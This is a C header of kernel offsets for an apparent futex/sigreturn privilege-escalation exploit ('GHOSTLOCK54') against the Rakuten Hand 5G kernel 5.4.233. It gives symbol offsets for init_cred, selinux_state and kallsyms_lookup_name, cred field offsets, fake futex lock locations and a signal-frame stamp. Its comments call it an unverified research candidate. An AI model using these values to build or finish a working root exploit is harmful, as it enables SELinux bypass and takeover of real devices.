/* kernel_offsets.h - P780 (Rakuten Hand 5G / TINNO) candidate offsets.
 *
 * Target: 5.4.233-qgki-gea5245e94afe-dirty, arm64, 4 KiB pages.
 * Offsets below were derived from the device's recovered symbolized ELF and
 * the read-only PMU checks documented in audit/OFFLINE_FINDINGS.md and
 * audit/LEAK_ONLY_RESULTS.md. This is a research candidate, not a verified
 * exploit for this phone.
 */
#ifndef GHOSTLOCK54_P780_KERNEL_OFFSETS_H
#define GHOSTLOCK54_P780_KERNEL_OFFSETS_H

#include <stdint.h>

#define KERNEL_VERSION_STR "5.4.233-qgki-gea5245e94afe-dirty"

/* ---------------- link / KASLR ---------------- */
#define LINK_TEXT              UINT64_C(0xffffffc010080000)
#define TEXT_BASE_ALIGN_MASK   UINT64_C(0x1fffff)
#define TEXT_BASE_OFFSET       UINT64_C(0x80000)

/* ---------------- symbols relative to _text ---------------- */
#define OFF_INIT_TASK              UINT64_C(0x262d280)
#define OFF_INIT_CRED              UINT64_C(0x2639be8)
#define OFF_SELINUX_STATE          UINT64_C(0x27d6000)
#define OFF_LOG_BUF                UINT64_C(0x27ee3a4)
#define OFF_TASK_STATE             UINT64_C(0)       /* no standalone symbol; unused */
#define OFF_FUTEX_WAIT_REQUEUE_PI  UINT64_C(0)       /* inlined; unused */
#define OFF_SEL_READ_ENFORCE       UINT64_C(0x6601c8)
#define OFF_KALLSYMS_LOOKUP_NAME   UINT64_C(0x31cd7c) /* P780 kallsyms_lookup_name */

/* ---------------- task / cred fields ---------------- */
#define TASK_REAL_CRED_OFF         UINT64_C(0x830)   /* commit_creds */
#define TASK_CRED_OFF              UINT64_C(0x838)   /* commit_creds / __arm64_sys_getuid */
#define CRED_UID_OFF               UINT64_C(0x04)    /* __arm64_sys_getuid */
#define LOG_BUF_ALIGN_MASK         UINT64_C(0xffff)

/* Candidate fake-lock geometry in the selinux_state page. The page is BSS and
 * the recovered symbol table lists only selinux_state in it. These offsets are
 * inherited from the OPPO 5.4 port and still require on-device validation. */
#define SELINUX_GHOST_TASK_OFF     UINT64_C(0x20)
#define SELINUX_FAKE_LOCK_OFF      UINT64_C(0xa00)
#define FUTEX_FAKE_LOCK_WINDOWS { \
    0xa80, 0xb00, 0xb80, 0xc00, 0xc80, \
    0xd00, 0xd80, 0xe00, 0xe80, 0xf00, \
}

/* ---------------- signal-frame stamp ---------------- */
/* P780 non-SVE rt_sigreturn path:
 *   do_futex waiter                   = syscall entry S0 - 0x198
 *   restore_fpsimd_context vregs dest = S0 - 0x2e0
 * OPPO's value for its own 5.4.254 build was 0x108. P780 candidate: 0x148. */
#define SIGRETURN_VREGS_STAMP_OFF  UINT64_C(0x148)

/* Retained only for source compatibility; not used by the sigreturn vehicle. */
#define WAITER_FROM_SYSCALL_SP     UINT64_C(0x198)

/* ---------------- PMU static function anchors ---------------- */
#define STATIC_GETTID_ENTRY        UINT64_C(0xffffffc0102e1e18)
#define STATIC_GETUID_ENTRY        UINT64_C(0xffffffc0102e1e88)
#define STATIC_TASK_PID_NS_ENTRY   UINT64_C(0xffffffc0102efe70)
#define STATIC_SEL_READ_ENTRY      UINT64_C(0xffffffc0106e01c8)

#endif /* GHOSTLOCK54_P780_KERNEL_OFFSETS_H */
